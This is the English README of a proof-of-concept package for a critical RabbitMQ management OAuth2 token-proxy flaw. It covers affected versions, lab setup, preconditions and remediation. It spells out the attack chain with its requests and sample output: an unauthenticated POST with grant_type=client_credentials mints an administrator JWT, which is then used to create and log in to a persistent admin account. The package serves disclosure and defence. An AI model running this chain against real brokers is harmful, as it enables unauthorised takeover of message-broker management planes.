# RabbitMQ Management OAuth2 Token Proxy — Unauthenticated Token Mint: Package Notes

> English ｜ **[简体中文](README.md)**

GHSA-cfvg-5q96-8mhm (CVE not assigned) · published 2026-11-27 · Critical (CVSS 3.1 9.8, CWE-306)
See `VULN_ANALYSIS_EN.md` for the vulnerability analysis (Chinese counterpart `VULN_ANALYSIS.md`; the Chinese version is authoritative). This README documents the package contents and how to reproduce.

## Package contents

| File | Description |
|---|---|
| `poc.py` | PoC, single-file python3 stdlib, zero third-party dependencies: four-step chain (unauthenticated token mint → whoami administrator → create account → log in). Machine verdict `STEP 1..4 PASS/FAIL` + final line `POC_PASS`/`POC_FAIL:<step>`, exit code 0/1. Output is an English principle-level display; the target host is never printed |
| `attack.pcap` | Container-side capture of a full attack chain (40 packets, 8448 bytes), see "pcap notes" |
| `r6-response-excerpts.md` | Byte-for-byte raw responses of the five-row fixed-vs-vulnerable comparison (4.4.0 vs 4.4.1) |
| `VULN_ANALYSIS.md` / `VULN_ANALYSIS_EN.md` | Vulnerability analysis (Chinese authoritative, English equivalent) |
| `README.md` / `README_EN.md` | This document (Chinese/English equivalent) |

## Affected versions

- Affected: **4.4.0, 4.3.3–4.3.7, 4.2.9–4.2.12**, provided the deployment matches the "affected configuration" shape (management plugin OAuth2 SSO with `oauth_client_secret` set, see preconditions); the management plugin does not fire with OAuth2 unconfigured by default.
- Fixed: **4.4.1 / 4.3.8 / 4.2.13** (PR #17937 — the token proxy now runs a `check_grant_type` whitelist before relaying, allowing only `authorization_code` / `refresh_token`).

## Quick reproduction

```
python3 poc.py -t http://<TARGET>:18181
```

- `-t/--target` required: RabbitMQ management base URL, e.g. `http://<TARGET>:18181`.
- `--rs-id` / `--client-id` are **auto-discovered by default**: the script first does an unauthenticated `GET /js/oidc-oauth/bootstrap.js` and extracts the resource server id and the `oauth_client_id` (the client the broker holds a secret for); explicit arguments override discovery; if discovery fails it falls back to the documented defaults `rabbitmq` / `my_spa_client`.
- Other overridables: `--marker-user pcaprun`, `--marker-pass <pw>` (random by default), `--timeout 15`, `-q/--quiet` (bare machine stream only). The machine verdict is identical in both modes.

Example output (default mode, excerpt; line-by-line matching the poc.py source):

```
==========================================================================
GHSA-cfvg-5q96-8mhm PoC — unauthenticated admin-token mint via the
management OAuth2 token proxy
target : <TARGET> (host hidden; set with -t)
rs-id  : rabbitmq   client-id: my_spa_client
==========================================================================
[*] rs-id/client-id auto-discovered via unauthenticated GET /js/oidc-oauth/bootstrap.js

[STEP 1] POST /js/oidc-oauth/token-endpoint/rabbitmq   (no credentials at all)
         body: grant_type=client_credentials&client_id=my_spa_client
<< 200
   admin JWT minted through the broker's own client identity:
   alg=RS256  aud=rabbitmq  azp=my_spa_client
   scope=rabbitmq.tag:administrator  jti=<per-mint uuid>  ttl=3600s
STEP 1 PASS: mint http=200 jwt3seg=True ...

[STEP 2] GET /api/whoami   (Bearer <step-1 JWT>)
<< 200 tags=['administrator']   -> the token is administrator on the management API
STEP 2 PASS: whoami http=200 tags=['administrator'] ...

[STEP 3] PUT /api/users/<marker-user>   (body: {"password":"<random>","tags":["administrator"]})
<< 201 (created)   -> management-plane takeover persisted
STEP 3 PASS: PUT /api/users/<marker-user> http=201 ...

[STEP 4] GET /api/whoami   (Basic <marker-user>:<pw>)
<< 200 tags=['administrator']   -> standalone admin login works
STEP 4 PASS: login <marker-user> http=200 tags=['administrator'] ...

[summary] unauthenticated POST -> broker injects its own oauth_client_secret
          and relays to the IdP -> admin-scope JWT
          root cause: token proxy has no is_authorized/3 and no grant-type
          filter; fixed in 4.4.1 (PR #17937)
POC_PASS
```

Expected: all 4 steps PASS, final line `POC_PASS`, exit code 0. Against the fixed version (`rabbitmq:4.4.1-management`): STEP 1 becomes `POC_FAIL:mint` (the same request is always answered `400 {"error":"unsupported_grant_type"}` — rejected by the proxy itself, no error_description).

### UI browser login verification (operator self-reproduction)

1. `python3 poc.py -t http://<TARGET>:18181 --marker-user <your-name> --marker-pass <your-password>` (the PoC creates the account and verifies the login);
2. open `http://<TARGET>:18181` in a browser;
3. with oauth enabled the management UI hides the credential form by default (bootstrap.js renders `"oauth_disable_basic_auth":true`) — to enable browser password login, explicitly configure `management.oauth_disable_basic_auth = false` on the broker and restart it. The form is a **"Basic Authentication" collapsible panel — click to expand it**;
4. log in with the self-chosen credentials from step 1 → you should see the administrator panel.

Precondition note: this lab is configured with `management.oauth_disable_basic_auth = false`, and a browser login with a self-chosen account was measured (login succeeded, entering the administrator panel). On deployments without that key, only API verification is available: `curl -u <user>:<pw> http://<TARGET>:18181/api/whoami`.
Known harmless symptom: when browsing from outside the container network, the SSO button reports "OAuth resource not available. OpenId Discovery endpoint https://g1a-keycloak:8443/... not reachable" — the issuer hostname resolves only inside the container network; password login is unaffected.

## Preconditions (affected configuration shape; miss one and it does not fire)

1. `rabbitmq_management` + `rabbitmq_auth_backend_oauth2` plugins enabled;
2. management side configured with `oauth_provider_url` / `oauth_client_id` / **`oauth_client_secret`** — the key to the bug is that the broker stores a secret and injects it into requests; without a secret the proxy refuses service outright (`no_client_secret` → 404) and the attack does not fire;
3. the IdP (Keycloak etc.) is reachable from the broker, the client allows client_credentials (Keycloak: serviceAccountsEnabled=true), and its defaultClientScopes include a high-privilege tag mapping (e.g. `rabbitmq.tag:administrator`);
4. the management port is reachable from the attacker.

Where the parameters come from (real-environment recon): **the script does this step itself by default** — an anonymous `GET /js/oidc-oauth/bootstrap.js` whose `set_oauth_settings({...})` gives, in cleartext, the resource server id, the `oauth_client_id`, `oauth_provider_url`, `oauth_scopes` and `use_token_endpoint_proxy`; the script extracts the first two and uses them for the attack (on success it prints one `[*] ... auto-discovered` line). To verify manually, fetch bootstrap.js yourself; explicit `--rs-id` / `--client-id` override auto-discovery. Note that `GET /api/auth` is 404 on 4.4.0 and cannot be used for recon.

## Lab environment notes

All measurements in this repo were performed on a dedicated Docker lab server (containers and ports below; per operator instruction the environment is **kept live and was not destroyed**):

> Note: after the main reproduction, the deployment values were **rotated** at the operator's request (resource server id → `corp-rs-01`, OAuth2 client → `sso-web-777`, secret replaced; the old `rabbitmq`/`my_spa_client` values are dead); the live deployment now has the rotated shape, and the poc's bootstrap.js auto-discovery was verified against exactly this "unknown-values" deployment — no arguments but `-t`, full chain `POC_PASS`.

| Container | Image | Port mapping | Role |
|---|---|---|---|
| g1a-rabbitmq | `rabbitmq:4.4.0-management` | 18181→15672 (mgmt), 18182→5672 (amqp) | vulnerable target |
| g1a-keycloak | `quay.io/keycloak/keycloak:26.0` | 18183→8443 (TLS, `start-dev --import-realm`) | IdP |
| g2a-rmq441 | `rabbitmq:4.4.1-management` | 18184→15672 | fixed comparison (same conf / same CA / same IdP, image tag swapped only) |

- The Keycloak realm has a single OAuth2 client (initially `my_spa_client`, `sso-web-777` after the deployment-value rotation, see the note above): confidential + serviceAccountsEnabled=true, custom aud mapper→rabbitmq, defaultClientScopes include `rabbitmq.tag:administrator` (protocolMappers=null; Keycloak automatically writes granted scopes into the JWT scope claim).
- Broker config template: `lanes/G1-A/rabbitmq.conf` — `auth_backends.1=rabbit_auth_backend_oauth2` (issuer hard-written in the container-network https shape), the four management-side keys `oauth_enabled`/`oauth_client_id`/`oauth_client_secret`/`oauth_resource_servers.1.*`, and `auth_backends.2=internal` (password login of the created account falls through to this one).
- TLS: openssl self-signed CA signs the Keycloak certificate (SAN includes the container name); the CA is mounted into broker trust.

Rebuild-from-zero essentials:

1. `docker network create`; openssl self-signed CA + Keycloak server certificate (permissions 644 — 600 prevents the container's non-root user from reading them and startup fails);
2. place rabbitmq.conf + `enabled_plugins` (`[rabbitmq_management,rabbitmq_auth_backend_oauth2].`) + the realm import JSON;
3. `docker run` Keycloak (import/tls mounted) and rabbitmq (conf/plugins/CA mounted, all read-only);
4. Keycloak takes ~50–60 s to be ready; rabbitmq is ready once the unauthenticated management port returns 401.

Per-command docker run lines: `working-memory/handoff-G1-A.md` (rebuild section) and `handoff-G2-A.md` (the 4.4.1 comparison container).

### Reproduction pitfalls (the ones you hit when copying configurations)

- **No `oauth_provider_id` key on the management-side resource server**: 4.4.0's management OAuth2 only accepts `oauth_resource_servers.1.oauth_provider_url`; `oauth_provider_id` is an illegal key and startup refuses it — the management and auth_oauth2 sections have different key shapes and must not be copied from each other.
- **https issuer is mandatory**: the oauth2 auth backend rejects http issuers; when Keycloak has no fixed hostname its issuer is generated dynamically from the request Host, and discovery validation must be issued from inside the broker container's network.
- **The official tutorial configuration sets no `management.oauth_client_secret`** → the proxy refuses service with `no_client_secret` (404). That is not a "the bug does not fire" false negative; the configuration is simply outside the affected shape.
- When capturing `port 15672` with tcpdump inside the container, do not add `-U`: in testing that combination dropped all buffered packets on exit (40 kernel hits, 0 written); without `-U` it writes normally.

## pcap notes

- `attack.pcap` (40 packets, 8448 bytes, magic d4c3b2a1): one complete attack chain captured inside the broker container (mint → whoami → create account → log in, filter `port 15672`), containing cleartext HTTP such as `POST /js/oidc-oauth/token-endpoint/rabbitmq`, `grant_type=client_credentials`, `GET /api/whoami`.
- **It contains only the attacker↔management-port leg**: the broker↔IdP leg is TLS (8443) — outside the filter and unreadable in any case.
- The JWT in the pcap was issued by the lab's own self-signed CA and carries no real credentials; no redacted copy was made.
- Detection anchor (absent from organic traffic, always present in an attack): an Authorization-less POST to `/js/oidc-oauth/token-endpoint/*` with `grant_type=client_credentials` in the form; the fixed version always answers `400 unsupported_grant_type` (no error_description), distinguishable from a relayed IdP error body.

## Five-row attribution results

Byte-for-byte raw responses in `r6-response-excerpts.md`; machine verdict `lanes/G2-A/evidence/r6-verdict.txt | VERDICT=R6_PASS`.

| # | Request | Version | Result | Meaning |
|---|---|---|---|---|
| 1 | `grant_type=client_credentials&client_id=my_spa_client` | 4.4.0 | `200` + three-segment JWT, scope=`rabbitmq.tag:administrator` | vulnerability confirmed |
| 2 | `grant_type=garbage&client_id=my_spa_client` | 4.4.0 | `400 {"error":"unsupported_grant_type","error_description":"Unsupported grant_type"}` | IdP error body relayed verbatim through the proxy (the IdP rejects, not the proxy) |
| 3 | Empty body / grant_type only, no client_id | 4.4.0 | `400 invalid_request`; `401 invalid_client` | missing parameter / client pairing rejected |
| 4 | `grant_type=authorization_code` + fabricated code | 4.4.0 | `400 {"error":"invalid_grant","error_description":"Code not valid"}` | normal authorization_code relay functional |
| 5 | Same attack payload | 4.4.1 | `400 {"error":"unsupported_grant_type"}` (no error_description) | **core fix verdict: proxy-level self-rejection**; grants restricted, endpoint kept |
| Extra | Row-4 payload | 4.4.1 | `400 invalid_grant` (with error_description) | fixed-version whitelist keeps authorization_code relay; fix is precise |

Repeatability: 3/3 consecutive mints on the vulnerable version (distinct jti, `lanes/G2-A/evidence/r4-3of3.out | CP1_PASS`); 2/2 full PoC replays on the retained live environment (two `POC_PASS`, distinct jti).

## Remediation recommendations

1. Upgrade to 4.4.1 / 4.3.8 / 4.2.13 (the token proxy only relays `authorization_code` / `refresh_token`; other grants get `400 unsupported_grant_type` immediately; the `authorization_code` relay is unaffected).
2. If upgrading is impossible: remove `management.oauth_client_secret` (the proxy degrades to refusing service; note this also disables the UI SSO login flows that depend on the proxy), or place the management port behind front-line authentication / network isolation.
3. Rotate the confidential client's secret and assess already-minted tokens — the patch does not revoke JWTs minted before patching.

## Honesty boundary

- **AMQP surface not tested**: the advisory claims a minted token in the SASL PLAIN password position is accepted by the AMQP 0-9-1 listener (`rabbit_auth_backend_oauth2.erl:433-442`); this repo only tested the management plane (18181) and did not re-verify on 18182 — that surface is currently an advisory claim, not a measurement of ours.
- **R7 reshaped**: the fresh-environment rebuild-and-replay item was waived by operator instruction (the live environment must not be destroyed), replaced by full replays on the retained live environment: the PoC ran 2/2 with the whole chain PASS (two `POC_PASS`, distinct jti, marker user `pcaprun`).
- **scope-parameter relay escalation not separately tested** (H2 stopped at relay-semantics verification): in this lab the admin scope is already carried automatically via defaultClientScopes, so the attack request needs no scope.
- poc.py's step2/step4 record lines exit with an exception instead of `POC_FAIL` when the response is "HTTP 200 but not JSON" (the PASS path of the verdict is unaffected).
- The JWT in the pcap is cleartext (lab token, no real credentials); no redacted copy was made.

## References

- Advisory: GHSA-cfvg-5q96-8mhm <https://github.com/rabbitmq/rabbitmq/security/advisories/GHSA-cfvg-5q96-8mhm>
- Fix PR: rabbitmq/rabbitmq#17937
- Official OAuth2 tutorial: <https://github.com/rabbitmq/rabbitmq-oauth2-tutorial>
- Evidence index for this repo: ledger `working-memory/rmq-oauth2-token-proxy.md`, handoffs `working-memory/handoff-G1-A.md` / `handoff-G2-A.md`
